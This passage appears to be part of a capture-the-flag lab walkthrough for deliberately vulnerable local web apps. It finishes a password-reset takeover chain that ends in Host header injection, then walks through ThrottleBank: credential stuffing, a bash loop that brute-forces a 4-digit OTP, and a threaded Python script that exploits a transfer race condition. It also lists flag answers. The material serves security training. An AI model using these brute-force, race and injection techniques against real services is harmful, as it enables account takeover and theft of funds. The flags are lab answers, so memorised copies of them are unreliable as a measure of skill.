Check the server console — the confirmation link now points at
`attacker-controlled-domain.evil`, with a fresh confirm token attached (in
reality, that domain is the attacker's, so they receive the click/request
directly instead of the real Vantage Corp domain).

```bash
curl -s "http://localhost:8998/confirm-reset?token=<confirm token from the console>"
```

**FINAL FLAG:** `RM{host_header_hijacked_confirm_full_takeover_final}`
`rwhitfield`'s password is now the one you chose.

---

## Chain Summary

```
[Recon]           User enumeration → confirm rwhitfield exists
    ↓
[Token]           Predictable reset token (sha256 of username + leaked salt) → accepted
    ↓
[2FA Bypass]      OTP resend endpoint leaks the code in its own response
    ↓
[Hijack]          Host header injection → confirmation link (and its token) sent to an attacker-controlled domain
    ↓
[Owned]           Confirm the change yourself → full account takeover
```

---

## What's Actually Vulnerable

| Bug | Location | Class |
|-----|----------|-------|
| User enumeration | `POST /forgot-password` — distinct message for valid vs. invalid username | OWASP A07 |
| Predictable reset token | `predictableToken()` — deterministic hash, no randomness, static leaked salt | OWASP A02 |
| OTP resend abuse | `POST /resend-otp` — echoes the fresh code back via `_debug_otp` | OWASP A02 |
| Host header injection | `POST /reset-password` — confirmation link built from raw `req.headers.host` | OWASP A05 |

---

## Progress Check

```bash
curl -s http://localhost:8998/api/chain-status
```

Returns where you are in the chain and a hint for the next step.

---

## Boss App 4 — ThrottleBank (Category 02-rate-limiting, port 10000)

**Category:** 02-rate-limiting
**Stack:** Node.js / Express
**Port:** 10000

---

## Scenario

ThrottleBank is a fintech startup. Their API has three rate-limiting vulnerabilities that individually look minor — together, they let an attacker drain a customer's account without ever knowing the victim's credentials.

## Quick Start

```bash
chmod +x run.sh
./run.sh   # port 10000
```

Visit: `http://localhost:10000`

Point Burp Suite at your browser before you start.

---

## Attack Chain

### Stage 1 — Credential Stuffing (`/api/login`)

No rate limit on the login endpoint. Brute-force your way in.

**Known accounts:** `jdoe / letmein123` | `victim / sunshine99`

```bash
curl -c cookies.txt -X POST http://localhost:10000/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"jdoe","password":"letmein123"}'
```

Successful login triggers an OTP (printed to server console).

---

### Stage 2 — OTP Brute Force (`/api/verify-otp`)

No rate limit on OTP verification. Brute-force the 4-digit code.

```bash
for code in $(seq -w 0 9999); do
  r=$(curl -s -b cookies.txt -X POST http://localhost:10000/api/verify-otp \
    -H "Content-Type: application/json" -d "{\"otp\":\"$code\"}")
  echo "$r" | grep -q transfer_token && echo "OTP: $code" && echo "$r" && break
done
```

A successful verify returns a `transfer_token`.

---

### Stage 3 — TOCTOU Race (`/api/transfer`)

The balance check and deduction are non-atomic — 100ms async gap between them. Fire 15 parallel transfers. They all pass the balance check before any deduction runs.

```bash
python3 -c "
import urllib.request, json, threading

def transfer():
    req = urllib.request.Request(
        'http://localhost:10000/api/transfer',
        data=json.dumps({'transfer_token': '<your_token>', 'amount': 490}).encode(),
        headers={'Content-Type': 'application/json', 'Cookie': 'tb_sess=<your_session>'})
    with urllib.request.urlopen(req, timeout=5) as r:
        d = json.loads(r.read())
        if d.get('flag'): print('FLAG:', d['flag'])

threads = [threading.Thread(target=transfer) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()
"
```

**Final Flag:** `TB{throttlebank_fully_drained_all_3_stages}` — appears when `attacker_balance >= 500`.

---

## Progress Check

```bash
curl http://localhost:10000/api/status
```

Shows current balances and which stages you've completed.

---

## Chain Summary

```
[Stage 1]  No login rate limit → credential stuffing → valid session
    ↓
[Stage 2]  No OTP rate limit → brute 4-digit code → transfer token
    ↓
[Stage 3]  TOCTOU race on transfer → spend more than the balance
    ↓
[Owned]    attacker_balance ≥ 500 → TB{throttlebank_fully_drained_all_3_stages}
```

---

